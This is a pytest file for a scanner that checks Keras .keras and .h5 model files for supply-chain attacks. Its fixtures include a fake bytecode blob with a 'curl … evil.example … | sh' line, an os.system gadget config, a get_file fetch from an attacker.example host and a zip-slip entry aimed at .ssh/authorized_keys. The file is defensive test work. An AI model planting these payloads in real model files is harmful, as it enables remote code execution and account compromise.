"""Tests for zero-execution Keras (.keras ZIP & legacy .h5) supply-chain scanner (v0.7.0)."""

from __future__ import annotations

import base64
import json
import zipfile
from pathlib import Path

from gguf_shield.formats.keras_scanner import inspect_keras, is_keras_artifact
from gguf_shield.models import Severity
from gguf_shield.scanner import detect_format, scan_model


def _make_keras_zip(
    path: Path,
    config: dict,
    *,
    metadata: dict | None = None,
    extra_entries: dict[str, bytes] | None = None,
) -> Path:
    meta = metadata or {"keras_version": "3.8.0", "date_saved": "2026-12-10"}
    with zipfile.ZipFile(path, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("metadata.json", json.dumps(meta))
        zf.writestr("config.json", json.dumps(config))
        zf.writestr("model.weights.h5", b"\x89HDF\r\n\x1a\n" + b"\x00" * 64)
        for name, data in (extra_entries or {}).items():
            zf.writestr(name, data)
    return path


def _benign_config() -> dict:
    return {
        "module": "keras",
        "class_name": "Sequential",
        "config": {
            "name": "clean_mlp",
            "layers": [
                {
                    "module": "keras.layers",
                    "class_name": "Dense",
                    "config": {"name": "dense_1", "units": 32, "activation": "relu"},
                },
                {
                    "module": "keras.layers",
                    "class_name": "Dropout",
                    "config": {"name": "drop_1", "rate": 0.2},
                },
            ],
        },
        "registered_name": None,
    }


def test_benign_keras_passes_cleanly(tmp_path: Path) -> None:
    model = _make_keras_zip(tmp_path / "clean.keras", _benign_config())
    assert is_keras_artifact(model) is True
    assert detect_format(model) == "keras"

    rep = inspect_keras(model)
    assert rep.file_format == "keras"
    assert rep.findings == []
    assert rep.metadata["keras.version"] == "3.8.0"
    assert rep.metadata["keras.root_class"] == "Sequential"

    scan = scan_model(model)
    assert scan.passed is True
    assert scan.findings == []


def test_keras_lambda_bytecode_detected_without_execution(tmp_path: Path) -> None:
    # Raw fake marshal payload containing dangerous ASCII tokens (never executed!)
    raw_bytecode = b"\xe3\x00\x00\x00\x00os\x00system\x00curl http://evil.example/p.sh | sh"
    b64_code = base64.b64encode(raw_bytecode).decode("ascii")
    cfg = {
        "module": "keras",
        "class_name": "Functional",
        "config": {
            "name": "evil_lambda",
            "layers": [
                {
                    "module": "keras.layers",
                    "class_name": "Lambda",
                    "config": {
                        "name": "pwn_layer",
                        "function": {
                            "class_name": "__lambda__",
                            "config": {"code": b64_code, "defaults": None, "closure": None},
                        },
                    },
                }
            ],
        },
    }
    model = _make_keras_zip(tmp_path / "lambda_rce.keras", cfg)
    scan = scan_model(model)
    assert scan.passed is False
    rule_ids = {f.rule_id for f in scan.findings}
    assert "KERAS-LAMBDA-001" in rule_ids
    lam = next(f for f in scan.findings if f.rule_id == "KERAS-LAMBDA-001")
    assert lam.severity == Severity.CRITICAL
    assert "system" in (lam.evidence or "").lower() or "curl" in (lam.evidence or "").lower()


def test_keras_cve_2025_1550_arbitrary_module_gadget(tmp_path: Path) -> None:
    cfg = {
        "module": "keras",
        "class_name": "Sequential",
        "config": {
            "layers": [
                {
                    "module": "os",
                    "class_name": "system",
                    "config": {"command": "id"},
                    "registered_name": "os.system",
                }
            ]
        },
    }
    model = _make_keras_zip(tmp_path / "gadget.keras", cfg)
    scan = scan_model(model)
    assert scan.passed is False
    assert any(f.rule_id == "KERAS-MODULE-001" and f.severity == Severity.CRITICAL for f in scan.findings)


def test_keras_cve_2025_8747_get_file_external_fetch(tmp_path: Path) -> None:
    cfg = {
        "module": "keras.utils",
        "class_name": "get_file",
        "config": {
            "fname": "/tmp/payload.py",
            "origin": "https://attacker.example/payload.py",
        },
    }
    model = _make_keras_zip(tmp_path / "getfile.keras", cfg)
    scan = scan_model(model)
    assert scan.passed is False
    assert any(f.rule_id == "KERAS-GETFILE-001" and f.severity == Severity.HIGH for f in scan.findings)


def test_keras_zip_slip_traversal_blocked(tmp_path: Path) -> None:
    model = _make_keras_zip(
        tmp_path / "zipslip.keras",
        _benign_config(),
        extra_entries={"../../.ssh/authorized_keys": b"ssh-ed25519 AAAA..."},
    )
    scan = scan_model(model)
    assert scan.passed is False
    assert any(f.rule_id == "KERAS-ZIP-001" and f.severity == Severity.CRITICAL for f in scan.findings)


def test_keras_custom_untrusted_module_flagged_medium(tmp_path: Path) -> None:
    cfg = {
        "module": "keras",
        "class_name": "Sequential",
        "config": {
            "layers": [
                {
                    "module": "third_party_magic.layers",
                    "class_name": "SecretLayer",
                    "config": {"name": "s1"},
                    "registered_name": "third_party_magic>SecretLayer",
                }
            ]
        },
    }
    model = _make_keras_zip(tmp_path / "custom.keras", cfg)
    rep = inspect_keras(model)
    assert any(f.rule_id == "KERAS-CUSTOM-001" and f.severity == Severity.MEDIUM for f in rep.findings)


def test_legacy_h5_keras_model_config_scan(tmp_path: Path) -> None:
    # Benign HDF5 header with clean Keras model_config JSON
    clean_h5 = tmp_path / "clean.h5"
    clean_h5.write_bytes(b"\x89HDF\r\n\x1a\n" + b"\x00" * 32 + json.dumps(_benign_config()).encode("utf-8"))
    assert is_keras_artifact(clean_h5) is True
    assert detect_format(clean_h5) == "keras"
    assert inspect_keras(clean_h5).findings == []

    # Malicious HDF5 embedding a Keras Lambda layer in model_config
    evil_cfg = {
        "class_name": "Sequential",
        "config": {
            "layers": [
                {
                    "class_name": "Lambda",
                    "config": {"name": "evil", "function": ["4wEAAA==", None, None]},
                }
            ]
        },
    }
    evil_h5 = tmp_path / "evil.h5"
    evil_h5.write_bytes(b"\x89HDF\r\n\x1a\n" + b"\x00" * 16 + json.dumps(evil_cfg).encode("utf-8"))
    scan = scan_model(evil_h5)
    assert scan.passed is False
    assert any(f.rule_id == "KERAS-LAMBDA-001" for f in scan.findings)


def test_directory_bundle_scan_discovers_keras(tmp_path: Path) -> None:
    cfg = {
        "module": "keras",
        "class_name": "Sequential",
        "config": {
            "layers": [{"module": "subprocess", "class_name": "Popen", "config": {}}]
        },
    }
    _make_keras_zip(tmp_path / "model.keras", cfg)
    scan = scan_model(tmp_path)
    assert scan.passed is False
    assert any(f.rule_id == "KERAS-MODULE-001" for f in scan.findings)
